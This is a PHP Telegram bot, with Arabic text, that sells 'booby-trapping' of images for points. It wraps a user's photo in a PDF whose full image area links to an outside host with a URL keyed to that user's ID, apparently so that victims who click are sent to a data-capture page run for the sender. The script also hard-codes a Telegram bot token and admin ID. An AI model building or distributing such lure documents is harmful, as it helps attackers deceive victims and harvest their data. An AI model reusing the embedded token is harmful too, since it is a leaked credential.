<?php  
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {  
    header("HTTP/1.1 403 Forbidden");  
    exit("Access Denied 🚫");  
}  
ob_start();  
$TOKEN = "8988554328:AAHBNXSABgM-mnHrQ1XK2Naod9vt3HFRurk";  
$admin = 7240148750;  
define("API_KEY", $TOKEN);  
  
function bot($method, $datas = []) {  
    $url = "https://api.telegram.org/bot" . API_KEY . "/" . $method;  
    $ch = curl_init();  
    curl_setopt($ch, CURLOPT_URL, $url);  
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);  
    curl_setopt($ch, CURLOPT_POSTFIELDS, $datas);  
    $res = curl_exec($ch);  
    curl_close($ch);  
    return json_decode($res, true);  
}  
  
# استقبال التحديث  
$update = json_decode(file_get_contents("php://input"));  
$message = $update->message ?? null;  
$callback = $update->callback_query ?? null;  
$chat_id = $message->chat->id ?? $callback->message->chat->id ?? null;  
$from_id = $message->from->id ?? $callback->from->id ?? null;  
$username = $message->from->username ?? $callback->from->username ?? "غير معروف";  
$text = $message->text ?? null;  
$data = $callback->data ?? null;  
  
$name = $message->from->first_name ?? "مجهول";  
$user = $username ?: "غير معروف";  
  
$m = explode("\n", file_get_contents("database/ID.txt"));  
$m1 = count($m) - 1;  
$c = $m1;  
  
if ($message && !in_array($from_id, $m) && $from_id != $admin) {  
    file_put_contents("database/ID.txt", $from_id . "\n", FILE_APPEND);  
  
    bot('sendMessage', [  
        'chat_id' => $admin,  
        'text' =>  
        "🔔 *تنبيه: مستخدم جديد انضم إلى البوت الخاص بك!*  
👨‍💼¦ اسمه »  [$name](tg://user?id=$from_id)  
🔱¦ معرفه »  [@$user](tg://user?id=$from_id)  
💳¦ ايديه »  [$from_id](tg://user?id=$from_id)  
📊 *عدد الأعضاء الكلي:* $c  
",  
        'parse_mode' => "MarkDown",  
    ]);  
}  
  
$users = file_exists("points.json") ? json_decode(file_get_contents("points.json"), true) : [];  
$settings = file_exists("settings.json") ? json_decode(file_get_contents("settings.json"), true) : ["price" => 10, "daily_gift" => 5];  
$step = file_exists("step_$from_id.txt") ? file_get_contents("step_$from_id.txt") : "";  
$daily_gifts = file_exists("daily_gifts.json") ? json_decode(file_get_contents("daily_gifts.json"), true) : [];  
  
if (!isset($users[$from_id])) $users[$from_id] = 0;  
  
function saveUsers($users)  
{  
    file_put_contents("points.json", json_encode($users, JSON_PRETTY_PRINT));  
}  
function saveSettings($settings)  
{  
    file_put_contents("settings.json", json_encode($settings, JSON_PRETTY_PRINT));  
}  
function saveDailyGifts($daily_gifts)  
{  
    file_put_contents("daily_gifts.json", json_encode($daily_gifts, JSON_PRETTY_PRINT));  
}  
function notJoinedChannels($chat_id, $channels)  
{  
    $notJoined = [];  
    foreach ($channels as $ch) {  
        $res = bot("getChat", ["chat_id" => $ch]);  
        $title = $res["result"]["title"] ?? $ch; // اسم القناة أو fallback لليوزر  
        $check = bot("getChatMember", ["chat_id" => $ch, "user_id" => $chat_id]);  
        $status = $check["result"]["status"] ?? "";  
        if (!in_array($status, ["member", "administrator", "creator"])) {  
            $notJoined[] = ["username" => str_replace("@","",$ch), "title" => $title];  
        }  
    }  
    return $notJoined;  
}  
  
$channels = ["@S7_MX3", "@S7_MX10","@S7_MX8", "@S7_MX0", "@S7_MX4"];  
function isMember($chat_id, $channels)  
{  
    foreach ($channels as $ch) {  
        $res = bot("getChatMember", ["chat_id" => $ch, "user_id" => $chat_id]);  
        $status = $res["result"]["status"] ?? "";  
        if (!in_array($status, ["member", "administrator", "creator"])) return false;  
    }  
    return true;  
}  
  
$home = [  
    [["text" => "☠️ 𓏺 تلغيم صوره 𓏺 ☠️", "callback_data" => "make_pdf"]],  
    [["text" => "💰 تجميع نقاط", "callback_data" => "points"],["text" => "🎁 الهدية اليومية", "callback_data" => "daily_gift"]],  
    [["text" => "• تواصل مع المطور •", "url" => "tg://user?id=$admin"]],  
];  
  
if ($from_id == $admin && $text == "/start") {  
    $panel = [  
        [['text' => "المشتركين 👥", 'callback_data' => "Allison"]],  
        [["text" => "➕ إضافة نقاط", "callback_data" => "add_points"], ["text" => "➖ حذف نقاط", "callback_data" => "remove_points"]],  
        [["text" => "⚙️ تعيين سعر التلغيم", "callback_data" => "set_price"]],  
        [["text" => "🎁 تعيين الهدية اليومية", "callback_data" => "set_daily_gift"]],  
    ];  
    bot("sendMessage", [  
        "chat_id" => $chat_id,  
        "text" => "🦞 اهلا عزيزي المطور IDLEB X اليك الاوامر 🦞\n\n⚙️ — — — — — — — — — — — — — — ⚙️",  
        "reply_markup" => json_encode([  
            "inline_keyboard" => $panel  
        ])  
    ]);  
}  
  
if (strpos($text, "/start") === 0) {  
    $notJoined = notJoinedChannels($chat_id, $channels);  
  
    if (!empty($notJoined)) {  
        $buttons = [];  
        foreach ($notJoined as $ch) {  
            $buttons[] = [["text" => "{$ch['title']}", "url" => "https://t.me/{$ch['username']}"]];  
        }  
  
        bot("sendMessage", [  
            "chat_id" => $chat_id,  
            "text" => "مرحباً! 🖲️          
للاستفادة من مميزات البوت 🚀 يجب الاشتراك في القنوات التالية فقط:        
        
✨ بالاشتراك ستحصل على:          
- تحديثات سريعة 📰          
- مميزات حصرية 🎁          
- نصائح احترافية 💡          
        
اشترك الآن وكن مميزاً! ✨        
  
📢 بعد إتمام الاشتراك، قم بإرسال رسالة /start للمتابعة",  
            "reply_markup" => json_encode(["inline_keyboard" => $buttons])  
        ]);  
        exit;  
    }  
  
    // 🔹 استخراج كود الدعوة (إن وُجد)  
    $parts = explode(" ", $text);  
    if (isset($parts[1])) {  
        $ref_id = intval($parts[1]);  
  
        // التحقق إن المستخدم مش هو نفسه، وإنه أول مرة يدخل من رابط إحالة  
        if ($ref_id != $from_id && !isset($users["joined_via"][$from_id])) {  
            $users["joined_via"][$from_id] = $ref_id; // نحفظ مين اللي دعاه  
            $users[$ref_id] = ($users[$ref_id] ?? 0) + 1; // نضيف نقطة للداعي  
            saveUsers($users);  
  
            bot("sendMessage", [  
                "chat_id" => $ref_id,  
                "text" => "🎉 تم انضمام مستخدم جديد عبر رابط دعوتك ! و لقد حصلت على (1) ₱"  
            ]);  
        }  
    }  
  
    $welcome = "💥🚀 أهلاً بك في بوت تلغيم الصور 🎭  
  
🔹 هذا البوت يتيح لك تلغيم صورة و تحويلها إلى ملف PDF ملغم ✨   
  
👤 المستخدم : @$username    
🆔 الايدي : $from_id  
💥 نقاط المستخدم : {$users[$from_id]} ₱  
💰 سعر كل عملية تلغيم : {$settings['price']} ₱
  
💠 خطوات الاستخدام 🤖🫆  
  
1- اضغط على زر تلغيم صورة  
2- أرسل الصورة المراد تلغيمها  
  
سيقوم البوت بإنشاء ملف PDF يحتوي على صورتك الملغمه ...";  
  
    bot("sendMessage", [  
        "chat_id" => $chat_id,  
        "text" => $welcome,  
        "reply_markup" => json_encode([  
            "inline_keyboard" => $home  
        ])  
    ]);  
}  
  
if($data){  
    if($data == "points"){  
        $bot_user = bot("getMe")["result"]["username"];  
        $link = "https://t.me/$bot_user?start=$from_id";  
        $text = "📥 رابط الدعوة الخاص بك :  
  
• كل شخص يدخل عبر الرابط تحصل على (1) ₱  
  
🔗 $link  
  
💥 نقاطك الحالية : {$users[$from_id]} ₱  
💰 سعر كل عملية تلغيم : {$settings['price']} ₱";  
  
        $back = [["text"=>"رجوع 🔙","callback_data"=>"back_home"]];  
        bot("editMessageText",[  
            "chat_id"=>$chat_id,  
            "message_id"=>$callback->message->message_id,  
            "text"=>$text,  
            "reply_markup"=>json_encode([  
            "inline_keyboard"=>[$back]  
            ])  
        ]);  
    }  
  
    if($data == "daily_gift"){  
        $today = date("Y-m-d");  
        $last_gift_date = $daily_gifts[$from_id] ?? "";  
        
        if($last_gift_date == $today) {  
            bot("answerCallbackQuery",[  
                "callback_query_id"=>$callback->id,  
                "text"=>"❌ لقد حصلت على الهدية اليومية مسبقاً! عد غداً.",  
                "show_alert"=>true  
            ]);  
        } else {  
            $gift_amount = $settings["daily_gift"];  
            $users[$from_id] += $gift_amount;  
            $daily_gifts[$from_id] = $today;  
            
            saveUsers($users);  
            saveDailyGifts($daily_gifts);  
            
            $text = "🎉 مبروك! لقد حصلت على {$gift_amount} ₱ كهدية يومية!\n\n💥 نقاطك الحالية: {$users[$from_id]} ₱";  
            
            $back = [["text"=>"رجوع 🔙","callback_data"=>"back_home"]];  
            bot("editMessageText",[  
                "chat_id"=>$chat_id,  
                "message_id"=>$callback->message->message_id,  
                "text"=>$text,  
                "reply_markup"=>json_encode([  
                    "inline_keyboard"=>[$back]  
                ])  
            ]);  
        }  
    }  
  
    if($data == "back_home"){  
        $welcome = "💥🚀 أهلاً بك في بوت تلغيم الصور 🎭  
  
🔹 هذا البوت يتيح لك تلغيم صورة و تحويلها إلى ملف PDF ملغم ✨   
  
👤 المستخدم : @$username    
🆔 الايدي : $from_id  
💥 نقاط المستخدم : {$users[$from_id]} ₱  
💰 سعر كل عملية تلغيم : {$settings['price']} ₱
  
💠 خطوات الاستخدام 🤖🫆  
  
1- اضغط على زر تلغيم صورة  
2- أرسل الصورة المراد تلغيمها  
  
سيقوم البوت بإنشاء ملف PDF يحتوي على صورتك الملغمه ...";  
  
        bot("editMessageText",[  
            "chat_id"=>$chat_id,  
            "message_id"=>$callback->message->message_id,  
            "text"=>$welcome,  
            "reply_markup"=>json_encode(["inline_keyboard"=>$home])  
        ]);  
    }  
  
    if($data == "make_pdf"){  
        if($users[$from_id] < $settings["price"]){  
            bot("answerCallbackQuery",[  
                "callback_query_id"=>$callback->id,  
                "text"=>"❌ ليس لديك نقاط كافية للتلغيم!",  
                "show_alert"=>true  
            ]);  
        } else {  
            file_put_contents("step_$from_id.txt","waiting_image");  
            bot("editMessageText",[  
                "chat_id"=>$chat_id,  
                "message_id"=>$callback->message->message_id,  
                "text"=>"📷 أرسل الآن الصورة التي تريد تلغيمها و تحويلها إلى ملف PDF : "  
            ]);  
        }  
    }  
}  
  
if($step == "waiting_image" && isset($message->photo)){  
    $price = $settings["price"];  
    if($users[$from_id] < $price){  
        bot("sendMessage",[  
            "chat_id"=>$chat_id,  
            "text"=>"❌ ليس لديك نقاط كافية لإجراء عملية التلغيم."  
        ]);  
        unlink("step_$from_id.txt");  
        exit;  
    }  

    // حفظ النقاط قبل الخصم
    $points_before = $users[$from_id];  

    // الخصم
    $users[$from_id] -= $price;  
    saveUsers($users);  

    // النقاط بعد الخصم
    $points_after = $users[$from_id];  

    $photo = end($message->photo);  
    $file_id = $photo->file_id;  
    $get = bot("getFile", ["file_id" => $file_id]);  
    $file_path = $get["result"]["file_path"];  
    $photo_url = "https://api.telegram.org/file/bot" . API_KEY . "/" . $file_path;  
    file_put_contents("photo.jpg", file_get_contents($photo_url));  

    $link = "https://camillecyrm.serv00.net/je/bt.php?id=$from_id";  
    require_once("fpdf.php");  
    $pdf = new FPDF();  
    $pdf->AddPage();  
    $pdf->Image("photo.jpg", 10, 20, 190);  
    $pdf->Link(10, 20, 190, 190, $link);  
    $pdf->Output("F","file.pdf");  

    bot("sendDocument", [  
        "chat_id" => $chat_id,  
        "document" => new CURLFile("file.pdf"),  
        "caption" => "📄 تم تلغيم الصورة وتحويلها إلى PDF 🔗"  
    ]);  

    // 🔔 إشعار للمطور
    bot("sendMessage", [
        "chat_id" => $admin,
        "text" => "🔔 *إشعار : تم تلغيم صورة جديدة!*\n\n" .
                 "👤 المستخدم : @$user\n" .
                 "🆔 الايدي : `$from_id`\n" .
                 "💳 عدد نقاطه قبل التلغيم : `$points_before` ₱\n" .
                 "💸 عدد نقاطه بعد التلغيم : `$points_after` ₱\n" .
                 "💰 السعر المخصوم : `$price` ₱",
        "parse_mode" => "Markdown"
    ]);

    unlink("photo.jpg");  
    unlink("file.pdf");  
    unlink("step_$from_id.txt");  
}
  
if($from_id == $admin){  
    if($step == "add_points_id"){  
        if(is_numeric($text)){  
            file_put_contents("step_$from_id.txt","add_points_amount:$text");  
     bot("sendMessage",[  
     "chat_id"=>$chat_id,  
     "text"=>"✅ أرسل عدد النقاط لإضافتها"  
            ]);  
        }  
    }  
    elseif(str_starts_with($step,"add_points_amount:")){  
        $target = explode(":",$step)[1];  
        if(is_numeric($text)){  
            $users[$target] = ($users[$target] ?? 0) + $text;  
            saveUsers($users);  
            unlink("step_$from_id.txt");  
            bot("sendMessage",[  
            "chat_id"=>$chat_id,  
            "text"=>"✅ تمت إضافة $text نقطة للمستخدم $target"  
            ]);  
        }  
    }  
    elseif($step == "remove_points_id"){  
        if(is_numeric($text)){  
            file_put_contents("step_$from_id.txt","remove_points_amount:$text");  
            bot("sendMessage",[  
            "chat_id"=>$chat_id,  
            "text"=>"❌ أرسل عدد النقاط لحذفها"  
            ]);  
        }  
    }  
    elseif(str_starts_with($step,"remove_points_amount:")){  
        $target = explode(":",$step)[1];  
        if(is_numeric($text)){  
            $users[$target] = max(0, ($users[$target] ?? 0) - $text);  
            saveUsers($users);  
            unlink("step_$from_id.txt");  
            bot("sendMessage",[  
            "chat_id"=>$chat_id,  
            "text"=>"✅ تم حذف $text نقطة من $target"  
            ]);  
        }  
    }  
    elseif($step == "set_price"){  
        if(is_numeric($text)){  
            $settings["price"] = $text;  
            saveSettings($settings);  
            unlink("step_$from_id.txt");  
            bot("sendMessage",[  
            "chat_id"=>$chat_id,  
            "text"=>"✅ تم تحديد سعر التلغيم بـ $text نقطة"  
            ]);  
        }  
    }  
    elseif($step == "set_daily_gift"){  
        if(is_numeric($text)){  
            $settings["daily_gift"] = $text;  
            saveSettings($settings);  
            unlink("step_$from_id.txt");  
            bot("sendMessage",[  
            "chat_id"=>$chat_id,  
            "text"=>"✅ تم تحديد الهدية اليومية بـ $text نقطة"  
            ]);  
        }  
    }  
}  
  
if($data){  
    if($data == "add_points" && $from_id == $admin){  
        file_put_contents("step_$from_id.txt","add_points_id");  
        bot("editMessageText",[  
            "chat_id"=>$chat_id,  
            "message_id"=>$callback->message->message_id,  
            "text"=>"👤 أرسل آيدي المستخدم لإضافة نقاط إليه",  
            "reply_markup"=>json_encode([  
                "inline_keyboard"=>[  
                    [["text"=>"❌ إلغاء العملية","callback_data"=>"back_admin"]]  
                ]  
            ])  
        ]);  
    }  
      
    if($data == "remove_points" && $from_id == $admin){  
        file_put_contents("step_$from_id.txt","remove_points_id");  
        bot("editMessageText",[  
            "chat_id"=>$chat_id,  
            "message_id"=>$callback->message->message_id,  
            "text"=>"👤 أرسل آيدي المستخدم لحذف نقاط منه",  
            "reply_markup"=>json_encode([  
                "inline_keyboard"=>[  
                    [["text"=>"❌ إلغاء العملية","callback_data"=>"back_admin"]]  
                ]  
            ])  
        ]);  
    }  
      
    if($data == "set_price" && $from_id == $admin){  
        file_put_contents("step_$from_id.txt","set_price");  
        bot("editMessageText",[  
            "chat_id"=>$chat_id,  
            "message_id"=>$callback->message->message_id,  
            "text"=>"💰 أرسل الآن سعر التلغيم الجديد",  
            "reply_markup"=>json_encode([  
                "inline_keyboard"=>[  
                    [["text"=>"❌ إلغاء العملية","callback_data"=>"back_admin"]]  
                ]  
            ])  
        ]);  
    }  
  
    if($data == "set_daily_gift" && $from_id == $admin){  
        file_put_contents("step_$from_id.txt","set_daily_gift");  
        bot("editMessageText",[  
            "chat_id"=>$chat_id,  
            "message_id"=>$callback->message->message_id,  
            "text"=>"🎁 أرسل الآن عدد نقاط الهدية اليومية",  
            "reply_markup"=>json_encode([  
                "inline_keyboard"=>[  
                    [["text"=>"❌ إلغاء العملية","callback_data"=>"back_admin"]]  
                ]  
            ])  
        ]);  
    }  
  
    if($data == "Allison" && $from_id == $admin){  
        bot('answercallbackquery',[  
            'callback_query_id'=>$update->callback_query->id,  
            'text'=>"عدد المشترڪين هو » $m1 «",  
            'show_alert'=>true,  
        ]);  
    }  
  
    if($data == "back_admin" && $from_id == $admin){  
        unlink("step_$from_id.txt");  
        $panel = [  
            [['text' => "المشتركين 👥", 'callback_data' => "Allison"]],  
            [["text" => "➕ إضافة نقاط", "callback_data" => "add_points"], ["text" => "➖ حذف نقاط", "callback_data" => "remove_points"]],  
            [["text" => "⚙️ تعيين سعر التلغيم", "callback_data" => "set_price"]],  
            [["text" => "🎁 تعيين الهدية اليومية", "callback_data" => "set_daily_gift"]],  
        ];  
        bot("editMessageText", [  
            "chat_id" => $chat_id,  
            "message_id" => $callback->message->message_id,  
            "text" => "🦞 اهلا عزيزي المطور IDLEB X اليك الاوامر 🦞\n\n⚙️ — — — — — — — — — — — — — — ⚙️",  
            "reply_markup" => json_encode([  
                "inline_keyboard" => $panel  
            ])  
        ]);  
    }  
}  
  
?> 
